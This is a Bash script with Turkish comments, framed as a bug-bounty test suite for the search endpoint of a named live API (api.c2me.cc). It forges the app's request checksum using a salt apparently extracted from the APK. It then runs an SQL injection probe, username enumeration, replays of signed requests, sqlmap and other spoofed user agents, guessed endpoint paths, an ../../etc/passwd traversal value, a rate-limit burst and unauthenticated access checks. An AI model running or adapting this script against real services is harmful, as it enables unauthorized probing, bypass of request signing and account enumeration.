#!/data/data/com.termux/files/usr/bin/bash
# C2ME /b/search — Bug Bounty baseline test suite
# Kullanım: ./c2m_bb_test.sh [arama_terimi]
# Not: Sadece status code ve kısa özet yazar, PII çekmez.

S="${1:-bipolar}"
BASE="https://api.c2me.cc"
UA='Connected2/3.394.1822300963 (samsung SM-S931B; Android 17; Scale/2.00)'
SLEEP=0.8   # rate-limit dostu

# --- checksum mantığı (orijinalden) ---
A=0x1003F
OFF=0x93
M=$(( (1 << 60) - 1 ))
SB='15CSD8J1B15A41MAS7D10UPM3G1T5'

gen_o() { python3 -c 'import random,string;print("".join(random.choices(string.ascii_letters+string.digits,k=32)))'; }

cksum() {
  python3 - "$1" << 'PY'
import sys
s=sys.argv[1]; A=0x1003F; OFF=0x93; M=(1<<60)-1
sb='15CSD8J1B15A41MAS7D10UPM3G1T5'
h=0x1865
for ch in (s+sb).encode('utf-8'):
    h=(h*A+ch+OFF)&M
print(h)
PY
}

# istek atan yardımcı: $1=url $2=UA(opsiyonel) $3=method(opsiyonel) $4=data(opsiyonel) $5=httpver(opsiyonel)
req() {
  local url="$1" ua="${2:-$UA}" method="${3:-GET}" data="${4:-}" ver="${5:-}"
  local args=(-s -o /dev/null -w "%{http_code}|%{time_total}|%{size_download}")
  [ -n "$ver" ] && args+=("--$ver")
  args+=(-X "$method" "$url" -H "User-Agent: $ua")
  [ -n "$data" ] && args+=(-d "$data")
  curl "${args[@]}"
}

line() { printf '%-42s %s\n' "$1" "$2"; }

echo "=============================================================="
echo " C2ME /b/search — Bug Bounty Baseline Test"
echo " Hedef: $BASE  |  s=$S"
echo "=============================================================="
sleep $SLEEP

# ---------- Baseline: geçerli checksum üret ----------
O=$(gen_o)
ST="${S}|${O}|"
CK=$(cksum "$ST")
URL_VALID="$BASE/b/search?s=$S&o=$O&checksum=$CK"
echo "[i] Denenen payload formatı: s|o|"
echo "[i] o=$O"
echo "[i] checksum=$CK"
echo

# ---------- TEST 1: geçerli istek (referans) ----------
R=$(req "$URL_VALID")
line "1. Geçerli checksum (referans)" "$R"
sleep $SLEEP

# ---------- TEST 2: checksum tamamen kaldırıldı ----------
URL_NO_CK="$BASE/b/search?s=$S&o=$O"
R=$(req "$URL_NO_CK")
line "2. Checksum parametresi YOK" "$R"
sleep $SLEEP

# ---------- TEST 3: boş/geçersiz checksum ----------
R=$(req "$BASE/b/search?s=$S&o=$O&checksum=0")
line "3. Geçersiz checksum (=0)" "$R"
sleep $SLEEP

# ---------- TEST 4: replay (aynı o + aynı checksum, 3 kez) ----------
echo "4. Replay testi (aynı o+checksum, 3 istek):"
for i in 1 2 3; do
  R=$(req "$URL_VALID")
  line "   deneme $i" "$R"
  sleep $SLEEP
done

# ---------- TEST 5: SQLi probe ----------
R=$(req "$BASE/b/search?s=${S}%27%20OR%20%271%27%3D%271&o=$O&checksum=$CK")
line "5. SQLi probe (s=' OR '1'='1)" "$R"
sleep $SLEEP

# ---------- TEST 6: User enumeration (5 kullanıcı adı) ----------
echo "6. User enumeration (kod|süre|boyut):"
for u in admin test user1 ali veli; do
  R=$(req "$BASE/b/search?s=$u&o=$O&checksum=$CK")
  line "   s=$u" "$R"
  sleep $SLEEP
done

# ---------- TEST 7: User-Agent spoofing ----------
R=$(req "$URL_VALID" "")
line "7a. Boş UA" "$R"
sleep $SLEEP
R=$(req "$URL_VALID" "Mozilla/5.0 (Windows NT 10.0; Win64; x64)")
line "7b. Tarayıcı UA" "$R"
sleep $SLEEP
R=$(req "$URL_VALID" "sqlmap/1.7")
line "7c. Bot UA (sqlmap)" "$R"
sleep $SLEEP

# ---------- TEST 8: Path varyasyonları ----------
echo "8. Path varyasyonları:"
for p in /search /api/search /v1/search /b/user/search /b/search/all; do
  R=$(req "$BASE$p?s=$S&o=$O&checksum=$CK")
  line "   $p" "$R"
  sleep $SLEEP
done

# ---------- TEST 9: HTTP metodu değişimi ----------
R=$(req "$BASE/b/search" "$UA" "POST" "s=$S&o=$O&checksum=$CK")
line "9a. POST /b/search" "$R"
sleep $SLEEP
R=$(req "$BASE/b/search" "$UA" "PUT" "s=$S&o=$O&checksum=$CK")
line "9b. PUT /b/search" "$R"
sleep $SLEEP

# ---------- TEST 10: CORS / güvenlik header'ları ----------
echo "10. Response header'ları:"
curl -sI --http2 "$URL_VALID" -H "User-Agent: $UA" \
  | grep -iE 'strict-transport|content-type|access-control|x-powered-by|server|cache-control|x-frame|x-content-type' \
  | sed 's/^/   /'
sleep $SLEEP

# ---------- TEST 11: Rate-limit (10 hızlı istek) ----------
echo "11. Rate-limit (10 istek, hızlı):"
CODES=""
for i in $(seq 1 10); do
  code=$(curl -s -o /dev/null -w "%{http_code}" --http2 \
    "$BASE/b/search?s=rl$i&o=$O&checksum=$CK" -H "User-Agent: $UA")
  CODES="$CODES $code"
done
line "   kodlar" "$CODES"
sleep $SLEEP

# ---------- TEST 12: Nonce (o) format validasyonu ----------
R=$(req "$BASE/b/search?s=$S&o=A&checksum=$CK")
line "12a. Çok kısa o (1 char)" "$R"
sleep $SLEEP
LONG_O=$(python3 -c 'print("A"*500)')
R=$(req "$BASE/b/search?s=$S&o=$LONG_O&checksum=$CK")
line "12b. Çok uzun o (500 char)" "$R"
sleep $SLEEP
R=$(req "$BASE/b/search?s=$S&o=../../etc/passwd&checksum=$CK")
line "12c. Path traversal o" "$R"
sleep $SLEEP

# ---------- TEST 13: HTTP/1.1 vs HTTP/2 ----------
R=$(req "$URL_VALID" "$UA" "GET" "" "http1.1")
line "13a. HTTP/1.1" "$R"
sleep $SLEEP
R=$(req "$URL_VALID" "$UA" "GET" "" "http2")
line "13b. HTTP/2" "$R"
sleep $SLEEP

# ---------- TEST 14: Auth'suz erişim (kritik!) ----------
echo "14. Auth kontrolü:"
R=$(req "$BASE/b/search?s=$S&o=$O&checksum=$CK")
line "   14a. Token/Cookie YOK" "$R"
sleep $SLEEP

# ---------- TEST 15: Gerçek binary'den salt doğrulaması ipucu ----------
echo
echo "[i] Not: sb sabiti ($SB) doğru değilse tüm testler 403 döner."
echo "    APK'dan doğrulamak için: strings app.apk | grep -E '^[A-Z0-9]{20,40}$'"

echo
echo "=============================================================="
echo " Bitti. Rapor için 'kod|süre|boyut' tablosunu kullan."
echo " 200 dönen testler = potansiyel zafiyet (kapsamı doğrula!)"
echo "=============================================================="
